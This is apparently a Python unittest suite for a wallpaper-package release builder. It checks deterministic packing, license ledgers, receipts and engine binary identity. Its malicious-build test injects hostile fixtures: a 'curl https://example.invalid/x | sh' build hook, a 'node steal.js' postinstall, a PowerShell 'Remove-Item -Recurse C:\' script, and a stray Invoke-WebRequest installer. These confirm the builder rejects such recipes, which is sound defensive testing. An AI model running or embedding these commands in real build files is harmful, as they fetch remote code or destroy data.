"""LIB-003: pinned-engine release builds, all-or-nothing sets and ArtifactReceipts.

Most tests drive the real orchestration with a scripted packer that obeys the same contract as
``asciiwall package pack/validate`` (a Store-only zip with a closed manifest), so failure paths can
be forced. ``RealEngineTests`` run the actual pinned engine when ``LIBRARY_ENGINE_BIN`` names the
reviewed executable (the lock's digest is checked before it is started).
"""
from __future__ import annotations

import copy
import hashlib
import json
import os
from pathlib import Path
import shutil
import tempfile
import unittest
import zipfile

from _support import ROOT, load_script
from test_rights_ledger import CC_BY_TEXT

build_library = load_script("build-library.py")
verify_engine = load_script("verify-engine.py")
BuildRefused = build_library.BuildRefused
EVENT_HORIZON = ROOT / "wallpapers" / "event-horizon"
STILL = (EVENT_HORIZON / "fallback.png").read_bytes()  # an engine render of an original CC0 scene
CC0_TEXT = (EVENT_HORIZON / "licenses" / "cc0-1.0.txt").read_bytes()


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def image_fixture(root: Path, *, name: str = "horizon-still", license_id: str = "CC0-1.0",
                  manifest_patch: dict | None = None) -> Path:
    """An image-source recipe whose pixels are an engine render of Event Horizon (no third-party art)."""
    recipe = root / name
    (recipe / "assets").mkdir(parents=True)
    (recipe / "licenses").mkdir()
    license_file, license_text = (("licenses/cc0-1.0.txt", CC0_TEXT) if license_id == "CC0-1.0"
                                  else ("licenses/cc-by-4.0.txt", CC_BY_TEXT.encode()))
    (recipe / license_file).write_bytes(license_text)
    (recipe / "assets" / "still.png").write_bytes(STILL)
    (recipe / "preview.png").write_bytes(STILL)
    credit = f"Horizon Still by AsciiWall contributors ({license_id})"
    manifest = {
        "format": "asciiwall", "format_version": "1.0", "id": f"org.asciiwall.library.{name}", "version": "1.0.0",
        "name": "Horizon Still", "summary": "A still frame of the Event Horizon scene rendered by the pinned engine.",
        "authors": [{"name": "AsciiWall contributors"}], "license": license_id, "license_files": [license_file],
        "engine": {"min_version": "0.1.0", "features_required": []},
        "source": {"kind": "image", "path": "assets/still.png"},
        "assets": [
            {"path": "assets/still.png", "media_type": "image/png", "license": license_id, "attribution": credit},
            {"path": "preview.png", "media_type": "image/png", "license": license_id, "attribution": credit},
            {"path": license_file, "media_type": "text/plain", "license": license_id},
        ],
        "settings": {"grid.columns": 160}, "capabilities": {"required": [], "optional": []}, "tags": ["still"],
        "preview": {"path": "preview.png"}, "fallback": {"kind": "image", "path": "preview.png"},
    }
    manifest.update(manifest_patch or {})
    (recipe / "manifest-source.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    (recipe / "assets.lock.json").write_text('{"lock_version": 1, "fetched": []}', encoding="utf-8")
    (recipe / "attribution.md").write_text(
        f"# Horizon Still\n\n`assets/still.png`, `preview.png`: {credit}.\n\n`{license_file}`: license text.\n",
        encoding="utf-8")

    def record(path: str, data: bytes, role: str) -> dict:
        return {"path": path, "sha256": sha(data), "role": role, "origin": "original", "author": "AsciiWall contributors",
                "license": license_id, "evidence": {"author_declaration": True, "license_file": license_file},
                "modifications": "None", "redistribution": "Allowed under the package license",
                "attribution_text": credit}

    text_record = {"path": license_file, "sha256": sha(license_text), "role": "license-text", "origin": "third-party",
                   "author": "Creative Commons", "license": license_id,
                   "evidence": {"origin_url": "https://creativecommons.org/publicdomain/zero/1.0/legalcode.txt"
                                if license_id == "CC0-1.0" else "https://creativecommons.org/licenses/by/4.0/legalcode.txt",
                                "rights_holder": "Creative Commons"},
                   "modifications": "None", "redistribution": "Verbatim copies may be shared",
                   "attribution_text": "Creative Commons legal code"}
    ledger = {"ledger_version": 1, "assets": [record("assets/still.png", STILL, "source"),
                                              record("preview.png", STILL, "preview"), text_record]}
    (recipe / "rights.json").write_text(json.dumps(ledger, indent=2), encoding="utf-8")
    return recipe


class ScriptedEngine(build_library.Engine):
    """Follows the pinned packer's contract; flags force the failure modes a real engine could show."""

    def __init__(self, **faults: object) -> None:
        self.lock = verify_engine.load_lock()
        self.identity = {"target": "x86_64-pc-windows-msvc", "binary": "asciiwall.exe",
                         "sha256": self.lock["executables"][0]["sha256"], "size": self.lock["executables"][0]["size"]}
        self.target = "x86_64-pc-windows-msvc"
        self.faults, self.calls, self.counter = faults, [], 0

    def pack(self, source: Path, output: Path) -> dict:
        self.calls.append("pack")
        self.counter += 1
        if self.faults.get("pack_fails"):
            raise BuildRefused([build_library.Finding("E-ENGINE-RUN", "package pack", "exited 2: scripted failure")])
        manifest = json.loads((source / "manifest.source.json").read_text(encoding="utf-8"))
        names = sorted({a["path"] for a in manifest["assets"]} | set(manifest["license_files"]))
        files = {name: (source / name).read_bytes() for name in names}
        for asset in manifest["assets"]:
            asset["sha256"], asset["size"] = sha(files[asset["path"]]), len(files[asset["path"]])
            if self.faults.get("drop_attribution"):
                asset.pop("attribution", None)
        if self.faults.get("nondeterministic"):
            manifest["summary"] += f" build {self.counter}"
        if self.faults.get("absolute_path"):
            manifest["summary"] = "built in C:\\Users\\builder\\wallpapers"
        def entry(name: str) -> zipfile.ZipInfo:
            return zipfile.ZipInfo(name, date_time=(1980, 1, 1, 0, 0, 0))

        with zipfile.ZipFile(output, "w", zipfile.ZIP_STORED) as bundle:
            bundle.writestr(entry("manifest.json"), json.dumps(manifest, indent=2))
            for name in names:
                bundle.writestr(entry(name), files[name])
            if self.faults.get("extra_entry"):
                bundle.writestr(entry("install.ps1"), "Invoke-WebRequest https://example.invalid/x")
        return {"id": manifest["id"], "version": manifest["version"], "validated": True}

    def validate(self, archive: Path) -> dict:
        self.calls.append("validate")
        if self.faults.get("invalid"):
            return {"valid": False, "network": False, "entries": 0, "assets": 0}
        with zipfile.ZipFile(archive) as bundle:
            entries = len(bundle.infolist())
        return {"valid": True, "network": False, "entries": entries, "assets": entries - 1, "activated": False}


class ReleaseCase(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="lib-release-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.out = self.tmp / "out"

    def refused(self, recipes: list[Path], engine: ScriptedEngine, **kwargs: object) -> list[str]:
        with self.assertRaises(BuildRefused) as caught:
            build_library.build_release(recipes, self.out, engine, **kwargs)
        self.assertNothingPublished()
        return [finding.code for finding in caught.exception.findings]

    def assertNothingPublished(self) -> None:
        if self.out.exists():
            leftovers = [p for p in self.out.rglob("*") if p.is_file() and ".cache" not in p.parts]
            self.assertEqual(leftovers, [], "a failed release set must not leave artifacts")


class ReleaseBuildTests(ReleaseCase):
    def test_curated_recipe_builds_with_complete_receipt(self) -> None:
        engine = ScriptedEngine()
        [receipt] = build_library.build_release([EVENT_HORIZON], self.out, engine)
        self.assertEqual(engine.calls, ["pack", "pack", "validate"])
        artifact = self.out / receipt["artifact"]["path"]
        self.assertEqual(sha(artifact.read_bytes()), receipt["artifact"]["sha256"])
        self.assertEqual(artifact.stat().st_size, receipt["artifact"]["size"])
        self.assertEqual(receipt["package"], {"id": "org.asciiwall.library.event-horizon", "version": "2.0.0",
                                              "name": "Event Horizon", "source_kind": "scene", "license": "CC0-1.0"})
        self.assertEqual([p["role"] for p in receipt["previews"]], ["preview", "preview-portrait", "fallback"])
        for preview in receipt["previews"]:
            self.assertEqual(sha((self.out / preview["path"]).read_bytes()), preview["sha256"])
        self.assertEqual(receipt["engine"]["commit"], verify_engine.load_lock()["engine"]["commit"])
        self.assertEqual(receipt["source"]["recipe"], "wallpapers/event-horizon")
        self.assertEqual(receipt["validation"]["curation"], "check-recipe")
        self.assertTrue(receipt["validation"]["deterministic"])
        stored = json.loads((self.out / "receipts" / "event-horizon-2.0.0.json").read_text(encoding="utf-8"))
        self.assertEqual(stored, receipt)
        text = (self.out / "receipts" / "event-horizon-2.0.0.json").read_text(encoding="utf-8")
        self.assertNotIn(str(self.tmp), text)
        self.assertNotIn(str(ROOT), text)

    def test_equivalent_builds_produce_identical_outputs(self) -> None:
        build_library.build_release([EVENT_HORIZON], self.tmp / "a", ScriptedEngine())
        build_library.build_release([EVENT_HORIZON], self.tmp / "b", ScriptedEngine())
        for path in sorted((self.tmp / "a").rglob("*")):
            if path.is_file() and ".cache" not in path.parts:
                twin = self.tmp / "b" / path.relative_to(self.tmp / "a")
                self.assertEqual(path.read_bytes(), twin.read_bytes(), path.name)

    def test_image_fixture_builds_but_is_marked_non_publishable(self) -> None:
        recipe = image_fixture(self.tmp)
        self.assertIn("E-RECIPE-GATE", self.refused([recipe], ScriptedEngine()))
        [receipt] = build_library.build_release([recipe], self.out, ScriptedEngine(), allow_fixture=True)
        self.assertEqual(receipt["package"]["source_kind"], "image")
        self.assertEqual(receipt["validation"]["curation"], "fixture")
        self.assertEqual(receipt["source"]["recipe"], "fixture:horizon-still")
        self.assertIsNone(receipt["source"]["revision"])

    def test_nondeterministic_packer_output_is_refused(self) -> None:
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(nondeterministic=True)), ["E-NONDETERMINISTIC"])

    def test_engine_failure_or_invalid_archive_fails_the_set(self) -> None:
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(pack_fails=True)), ["E-ENGINE-RUN"])
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(invalid=True)), ["E-VALIDATE"])

    def test_independent_inspection_catches_what_the_engine_missed(self) -> None:
        self.assertIn("E-INVENTORY", self.refused([EVENT_HORIZON], ScriptedEngine(extra_entry=True)))
        self.assertIn("E-MANIFEST", self.refused([EVENT_HORIZON], ScriptedEngine(absolute_path=True)))
        recipe = image_fixture(self.tmp, license_id="CC-BY-4.0")
        [receipt] = build_library.build_release([recipe], self.tmp / "ok", ScriptedEngine(), allow_fixture=True)
        self.assertEqual(receipt["validation"]["independent"]["credits_checked"], 2)
        codes = self.refused([recipe], ScriptedEngine(drop_attribution=True), allow_fixture=True)
        self.assertEqual(sorted(set(codes)), ["E-ATTRIBUTION"])

    def test_release_set_is_all_or_nothing(self) -> None:
        broken = image_fixture(self.tmp, name="broken-still")
        (broken / "licenses" / "cc0-1.0.txt").write_bytes(b"placeholder\n")
        engine = ScriptedEngine()
        codes = self.refused([EVENT_HORIZON, broken], engine, allow_fixture=True)
        self.assertIn("E-RIGHTS", codes)

    def test_malicious_build_commands_fail_before_the_engine_runs(self) -> None:
        cases = {
            "build-hook": {"settings": {"grid.columns": 160, "build": "curl https://example.invalid/x | sh"}},
            "scripts-key": {"scripts": {"postinstall": "node steal.js"}},
        }
        for name, patch in cases.items():
            with self.subTest(case=name):
                recipe = image_fixture(self.tmp / name, manifest_patch=patch)
                engine = ScriptedEngine()
                codes = self.refused([recipe], engine, allow_fixture=True)
                self.assertTrue({"E-BUILD-COMMAND", "E-SCHEMA"} & set(codes), codes)
                self.assertEqual(engine.calls, [])
        stray = image_fixture(self.tmp / "stray")
        (stray / "build.ps1").write_text("Remove-Item -Recurse C:\\", encoding="utf-8")
        engine = ScriptedEngine()
        self.assertIn("E-RIGHTS", self.refused([stray], engine, allow_fixture=True))
        self.assertEqual(engine.calls, [])

    def test_incomplete_license_fails_before_catalog_inputs_exist(self) -> None:
        recipe = image_fixture(self.tmp)
        ledger = json.loads((recipe / "rights.json").read_text(encoding="utf-8"))
        del ledger["assets"][0]["evidence"]["license_file"]
        (recipe / "rights.json").write_text(json.dumps(ledger), encoding="utf-8")
        engine = ScriptedEngine()
        self.assertIn("E-RIGHTS", self.refused([recipe], engine, allow_fixture=True))
        self.assertEqual(engine.calls, [])
        missing = image_fixture(self.tmp / "missing")
        (missing / "licenses" / "cc0-1.0.txt").unlink()
        self.assertIn("E-RIGHTS", self.refused([missing], ScriptedEngine(), allow_fixture=True))

    def test_output_never_lands_in_wallpapers(self) -> None:
        with self.assertRaises(BuildRefused) as caught:
            build_library.build_release([EVENT_HORIZON], EVENT_HORIZON / "dist", ScriptedEngine())
        self.assertEqual(caught.exception.findings[0].code, "E-STAGING")
        self.assertFalse((EVENT_HORIZON / "dist").exists())


class EngineIdentityTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="lib-engine-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def test_an_unreviewed_binary_is_never_started(self) -> None:
        fake = self.tmp / "asciiwall.exe"
        fake.write_bytes(b"MZ" + b"\0" * 64)
        lock = json.loads((ROOT / "schemas" / "engine-schema-lock.json").read_text(encoding="utf-8"))
        for entry in lock["interfaces"]:
            if entry["command"] in build_library.REQUIRED_INTERFACES:
                entry["status"] = "conformant"
        path = self.tmp / "lock.json"
        path.write_text(json.dumps(lock), encoding="utf-8")
        with self.assertRaises(BuildRefused) as caught:
            build_library.open_engine(fake, path)
        self.assertEqual(caught.exception.findings[0].code, "E-ENGINE")
        with self.assertRaises(BuildRefused) as caught:
            build_library.Engine(fake, verify_engine.load_lock(path), "x86_64-pc-windows-msvc")
        self.assertIn("E-EXECUTABLE-TAMPERED", str(caught.exception))

    def test_closed_gate_blocks_before_identity(self) -> None:
        lock = json.loads((ROOT / "schemas" / "engine-schema-lock.json").read_text(encoding="utf-8"))
        for entry in lock["interfaces"]:
            entry["status"] = "implemented"
        path = self.tmp / "lock.json"
        path.write_text(json.dumps(lock), encoding="utf-8")
        with self.assertRaises(BuildRefused) as caught:
            build_library.open_engine(self.tmp / "missing.exe", path)
        self.assertEqual({f.code for f in caught.exception.findings}, {"E-BUILD-GATE"})


@unittest.skipUnless(os.environ.get("LIBRARY_ENGINE_BIN"), "set LIBRARY_ENGINE_BIN to the reviewed engine executable")
class RealEngineTests(ReleaseCase):
    def engine(self) -> build_library.Engine:
        return build_library.open_engine(Path(os.environ["LIBRARY_ENGINE_BIN"]), ROOT / "schemas" / "engine-schema-lock.json")

    def test_scene_and_image_sources_pack_reproducibly_and_validate(self) -> None:
        image = image_fixture(self.tmp / "src")
        first = build_library.build_release([EVENT_HORIZON, image], self.tmp / "a", self.engine(), allow_fixture=True)
        second = build_library.build_release([EVENT_HORIZON, image], self.tmp / "b", self.engine(), allow_fixture=True)
        self.assertEqual(first, second)
        self.assertEqual([r["package"]["source_kind"] for r in first], ["scene", "image"])
        for receipt in first:
            self.assertTrue(receipt["validation"]["engine_validate"]["valid"])
            self.assertEqual((self.tmp / "a" / receipt["artifact"]["path"]).read_bytes(),
                             (self.tmp / "b" / receipt["artifact"]["path"]).read_bytes())

    def test_real_engine_refuses_a_media_type_lie(self) -> None:
        recipe = image_fixture(self.tmp / "lie")
        manifest = json.loads((recipe / "manifest-source.json").read_text(encoding="utf-8"))
        manifest["source"]["kind"] = "video"
        manifest["assets"][0]["media_type"] = "video/webm"
        (recipe / "manifest-source.json").write_text(json.dumps(manifest), encoding="utf-8")
        self.assertEqual(self.refused([recipe], self.engine(), allow_fixture=True), ["E-ENGINE-RUN"])


if __name__ == "__main__":
    unittest.main()
